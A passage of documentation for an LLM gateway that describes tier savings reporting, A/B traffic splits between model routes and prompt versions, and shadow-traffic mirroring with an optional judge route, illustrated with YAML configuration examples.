| Metric | `aether_gateway_tier_decisions_total{route, classified, tier, source}`, `source` = `classifier`, `shadow` or `override` |
| Caching | The serving tier's `cache:` block; the tiered route has no chain or cache of its own |
| Validation | Tiers must be chain routes in the same file (no nested tiered routes) |

**Estimated savings.** When cheap serves, the same usage is priced at the strong tier's first chain member; the difference (never negative; `0` when strong served, the strong model is unpriced, or on a cache hit) appears in `X-Aether-Tier-Savings-USD` (non-streamed), `aether.tier_savings_usd` (final stream chunk), the request log's `tier_savings_usd`, `aether_gateway_tier_savings_usd_total{route}`, and per tiered route in `GET /admin/costs`. Those totals are rebuilt from the request log at startup, so they cover only the rows it still holds (lite mode keeps the latest `aether.lite.request-log.capacity` rows; the in-memory log starts empty). To estimate on your own traffic, run shadow mode first.

## A/B traffic split between routes

[Beta](feature-status.md#beta) · Completed in 1.6.0.

An A/B route splits real traffic between chain routes to compare a candidate model, provider or chain with the current one:

```yaml
routes:
  - alias: chat-v1
    chain:
      - { provider: openai, model: gpt-4o-mini }
  - alias: chat-v2
    chain:
      - { provider: gemini, model: gemini-2.0-flash }
  - alias: chat
    strategy: ab
    sticky: key            # key (default) or session
    arms:
      - { name: control,   route: chat-v1, weight: 90 }
      - { name: candidate, route: chat-v2, weight: 10 }
```

- **Split.** Proportional to `weight`; `0` takes an arm out of rotation.
- **Stickiness.** Assignment hashes the alias with the API key (`sticky: key`; client IP when anonymous) or `X-Aether-Session-Id` (`sticky: session`, falling back to the key), so a caller keeps its arm across requests and restarts. Changing weights moves only callers whose bucket crosses a boundary.
- **Visibility.** `X-Aether-AB-Arm` header; request log `route_alias` (A/B alias) and `ab_arm`; `aether_gateway_ab_assignments_total{route, arm}`.
- **Behaviour.** Quota, PII redaction, caching, failover and pricing follow the serving arm as if called directly. A failing arm never moves to another arm.
- **Validation.** Arms must be chain routes in the same file, with unique names and weights summing above zero.

### A/B between prompt versions

An arm can set `prompt:` to a version or alias of a [registry prompt](prompts.md#the-prompt-registry). A request sending `X-Aether-Prompt: <name>@<anything>` then renders that arm's version instead:

```yaml
  - alias: support
    strategy: ab
    sticky: session
    arms:
      - { name: control,   route: chat-v1, weight: 50, prompt: 3 }
      - { name: candidate, route: chat-v1, weight: 50, prompt: 4 }   # or an alias, e.g. prompt: candidate
```

Same sticky hash as the route. `X-Aether-Prompt-Version` reports the rendered version. Arms without `prompt:` and requests without `X-Aether-Prompt` are unaffected. Only on `/v1/chat/completions`.

### Shadow traffic

[Beta](feature-status.md#beta) · New in 1.6.0; streamed requests are mirrored but not judged.

A chain route can mirror a share of requests to a candidate route. The client only gets the primary response; the candidate runs afterwards in the background, adding no latency and never surfacing errors:

```yaml
  - alias: chat
    chain:
      - { provider: openai, model: gpt-4o-mini }
    shadow:
      route: chat-v2           # a chain route in the same file; any provider
      percent: 10              # share of requests mirrored, 0-100
      daily_budget_usd: 5.00   # shadow spend per UTC day; 0 or absent mirrors nothing
      judge: judge-route       # optional: a chain route that scores the candidate's answer
```

- **Off by default**; each request is mirrored with probability `percent`/100.
- **What is sent.** The request as dispatched to the primary, so [PII redaction](security.md#pii-redaction), payload limits and optimisations already apply. Never streamed.
- **Separate budget.** Shadow calls don't touch the caller's key quota, [customer budget](cost.md#per-customer-monthly-budgets), spend-anomaly baseline or request log. They are priced normally, counted in request metrics under key tag `shadow`, and charged to `daily_budget_usd`; once the day's candidate plus judge spend reaches it, mirroring stops until midnight UTC (`aether_gateway_shadow_requests_total{outcome="skipped_budget"}`).
- **Records.** Candidate status, latency, tokens, cost and answer next to the primary's latency and answer, at `GET /admin/experiments/shadow/{route}/records`. The primary answer is stored only when no PII was redacted. Stored in Postgres (full) or SQLite (lite; memory without a data directory); deleted after `aether.shadow.retention-days` (default 30, [configuration](../configuration.md)).
- **Judge.** With `judge:`, a successful shadow call is scored by the judge route (any provider) from 1 (candidate much worse) to 10 (much better), 5 = as good, given the latest user message and both answers. Its cost counts toward the shadow budget; a non-1-10 reply leaves the record unscored. Streamed primaries are mirrored but not judged.
- **Validation.** `route` and `judge` must be chain routes in the same file; `percent` 0-100.
- On an A/B or tiered route, the serving chain route's `shadow:` block applies.

### Comparing arms and shadows

`GET /admin/experiments` (console **Experiments** screen) shows per A/B arm: requests, error rate, average latency, total and average cost; per shadowed route: mirrored calls, candidate error rate and latency vs primary latency, shadow spend and average judge score.
